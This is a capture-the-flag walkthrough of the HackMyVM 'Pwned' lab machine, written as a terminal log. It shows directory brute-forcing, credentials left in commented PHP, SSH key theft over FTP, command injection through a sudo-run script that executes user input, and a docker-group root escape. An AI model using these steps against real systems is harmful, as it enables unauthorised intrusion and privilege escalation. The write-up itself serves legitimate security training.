---
date: 2024-11-10T20:25:11+08:00
title : 'HackMyVM-Pwned'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ ftp 192.168.31.159
Connected to 192.168.31.159.
220 (vsFTPd 3.0.3)
Name (192.168.31.159:dingtom): anonymous
530 Permission denied.
ftp: Login failed

$ curl http://192.168.31.159
 <!DOCTYPE html>
<html>
<head>
<title>Pwned....!!</title>
</head>
<body>

<h1>  vanakam nanba (Hello friend) </h1>
<p></p>

<p>
<pre>



                                                                                                                 dddddddd
  PPPPPPPPPPPPPPPPP                                                                                              d::::::d
  P::::::::::::::::P                                                                                             d::::::d
  P::::::PPPPPP:::::P                                                                                            d::::::d
  PP:::::P     P:::::P                                                                                           d:::::d
    P::::P     P:::::Pwwwwwww           wwwww           wwwwwwwnnnn  nnnnnnnn        eeeeeeeeeeee        ddddddddd:::::d
    P::::P     P:::::P w:::::w         w:::::w         w:::::w n:::nn::::::::nn    ee::::::::::::ee    dd::::::::::::::d
    P::::PPPPPP:::::P   w:::::w       w:::::::w       w:::::w  n::::::::::::::nn  e::::::eeeee:::::ee d::::::::::::::::d
    P:::::::::::::PP     w:::::w     w:::::::::w     w:::::w   nn:::::::::::::::ne::::::e     e:::::ed:::::::ddddd:::::d
    P::::PPPPPPPPP        w:::::w   w:::::w:::::w   w:::::w      n:::::nnnn:::::ne:::::::eeeee::::::ed::::::d    d:::::d
    P::::P                 w:::::w w:::::w w:::::w w:::::w       n::::n    n::::ne:::::::::::::::::e d:::::d     d:::::d
    P::::P                  w:::::w:::::w   w:::::w:::::w        n::::n    n::::ne::::::eeeeeeeeeee  d:::::d     d:::::d
    P::::P                   w:::::::::w     w:::::::::w         n::::n    n::::ne:::::::e           d:::::d     d:::::d
  PP::::::PP                  w:::::::w       w:::::::w          n::::n    n::::ne::::::::e          d::::::ddddd::::::dd
  P::::::::P                   w:::::w         w:::::w           n::::n    n::::n e::::::::eeeeeeee   d:::::::::::::::::d
  P::::::::P                    w:::w           w:::w            n::::n    n::::n  ee:::::::::::::e    d:::::::::ddd::::d
  PPPPPPPPPP                     www             www             nnnnnn    nnnnnn    eeeeeeeeeeeeee     ddddddddd   ddddd





        A last note from Attacker :)

                   I am Annlynn. I am the hacker hacked your server with your employees but they don't know how i used them.
                   Now they worry about this. Before finding me investigate your employees first. (LOL) then find me Boomers XD..!!


            </pre>
 </p>

</body>
</html>



<!-- I forgot to add this on last note
     You are pretty smart as i thought
     so here i left it for you
     She sings very well. l loved it  -->

$ gobuster dir -u http://192.168.31.159/ --wordlist=/usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
/nothing              (Status: 301) [Size: 318] [--> http://192.168.31.159/nothing/]
/server-status        (Status: 403) [Size: 279]
/hidden_text          (Status: 301) [Size: 322] [--> http://192.168.31.159/hidden_text/]

$ wget http://192.168.31.159/hidden_text/secret.dic
$ cat secret.dic
/hacked
/vanakam_nanba
/hackerman.gif
/facebook
/whatsapp
/instagram
/pwned
/pwned.com
/pubg
/cod
/fortnite
/youtube
/kali.org
/hacked.vuln
/users.vuln
/passwd.vuln
/pwned.vuln
/backup.vuln
/.ssh
/root
/home

$ gobuster dir -u http://192.168.31.159/ --wordlist=secret.dic
/pwned.vuln           (Status: 301) [Size: 321] [--> http://192.168.31.159/pwned.vuln/]

$ curl http://192.168.31.159/pwned.vuln/
<!DOCTYPE html>
<html>
<head>
        <title>login</title>
</head>
<body>
                <div id="main">
                        <h1> vanakam nanba. I hacked your login page too with advanced hacking method</h1>
                        <form method="POST">
                        Username <input type="text" name="username" class="text" autocomplete="off" required>
                        Password <input type="password" name="password" class="text" required>
                        <input type="submit" name="submit" id="sub">
                        </form>
                        </div>
</body>
</html>




<?php
//      if (isset($_POST['submit'])) {
//              $un=$_POST['username'];
//              $pw=$_POST['password'];
//
//      if ($un=='ftpuser' && $pw=='B0ss_B!TcH') {
//              echo "welcome"
//              exit();
// }
// else
//      echo "Invalid creds"
// }
?>

$ ftp 192.168.31.159
Connected to 192.168.31.159.
220 (vsFTPd 3.0.3)
Name (192.168.31.159:dingtom): ftpuser
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||34335|)
150 Here comes the directory listing.
drwxr-xr-x    2 0        0            4096 Jul 10  2020 share
226 Directory send OK.

ftp> cd share
250 Directory successfully changed.
ftp> ls
229 Entering Extended Passive Mode (|||37762|)
150 Here comes the directory listing.
-rw-r--r--    1 0        0            2602 Jul 09  2020 id_rsa
-rw-r--r--    1 0        0              75 Jul 09  2020 note.txt
226 Directory send OK.

ftp> mget *
mget id_rsa [anpqy?]? y
229 Entering Extended Passive Mode (|||39124|)
150 Opening BINARY mode data connection for id_rsa (2602 bytes).
100% |****************************************************************************************|  2602        1.83 MiB/s    00:00 ETA
226 Transfer complete.
2602 bytes received in 00:00 (1.08 MiB/s)
mget note.txt [anpqy?]? y
229 Entering Extended Passive Mode (|||52766|)
150 Opening BINARY mode data connection for note.txt (75 bytes).
100% |****************************************************************************************|    75       43.15 KiB/s    00:00 ETA
226 Transfer complete.
75 bytes received in 00:00 (28.27 KiB/s)
ftp> bye
221 Goodbye.

$ cat note.txt

Wow you are here

ariana won't happy about this note

sorry ariana :(

$ chmod 600 id_rsa
$ ssh -i id_rsa ariana@192.168.31.159
Linux pwned 4.19.0-9-amd64 #1 SMP Debian 4.19.118-2+deb10u1 (2020-06-07) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Fri Jul 10 13:03:23 2020 from 192.168.18.70
ariana@pwned:~$ id
uid=1000(ariana) gid=1000(ariana) groups=1000(ariana),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev),111(bluetooth)

ariana@pwned:~$ cat ariana-personal.diary user1.txt
Its Ariana personal Diary :::

Today Selena fight with me for Ajay. so i opened her hidden_text on server. now she resposible for the issue.

congratulations you Pwned ariana

Here is your user flag ↓↓↓↓↓↓↓

fb8d98be1265dd88bac522e1b2182140

Try harder.need become root

ariana@pwned:/home$ cat messenger.sh
#!/bin/bash

clear
echo "Welcome to linux.messenger "
                echo ""
users=$(cat /etc/passwd | grep home |  cut -d/ -f 3)
                echo ""
echo "$users"
                echo ""
read -p "Enter username to send message : " name
                echo ""
read -p "Enter message for $name :" msg
                echo ""
echo "Sending message to $name "

$msg 2> /dev/null

                echo ""
echo "Message sent to $name :) "
                echo ""
ariana@pwned:/home$ sudo -u selena ./messenger.sh
Welcome to linux.messenger

ariana:
selena:
ftpuser:

Enter username to send message : bash

Enter message for bash :bash

Sending message to bash
id
uid=1001(selena) gid=1001(selena) groups=1001(selena),115(docker)

ariana@pwned:~$ cd selena
ariana@pwned:~$ ls
selena-personal.diary  user2.txt
ariana@pwned:~$ cat user2.txt
711fdfc6caad532815a440f7f295c176

You are near to me. you found selena too.

Try harder to catch me

ariana@pwned:~$ cat selena-personal.diary
Its Selena personal Diary :::

Today Ariana fight with me for Ajay. so i left her ssh key on FTP. now she resposible for the leak.

selena@pwned:~$ docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# id
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4(adm),6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
# cd ~
# cat root.txt
4d4098d64e163d2726959455d046fd7c



You found me. i dont't expect this （◎ . ◎）

I am Ajay (Annlynn) i hacked your server left and this for you.

I trapped Ariana and Selena to takeover your server :)


You Pwned the Pwned congratulations :)

share the screen shot or flags to given contact details for confirmation

Telegram   https://t.me/joinchat/NGcyGxOl5slf7_Xt0kTr7g

Instgarm   ajs_walker

Twitter    Ajs_walker
```
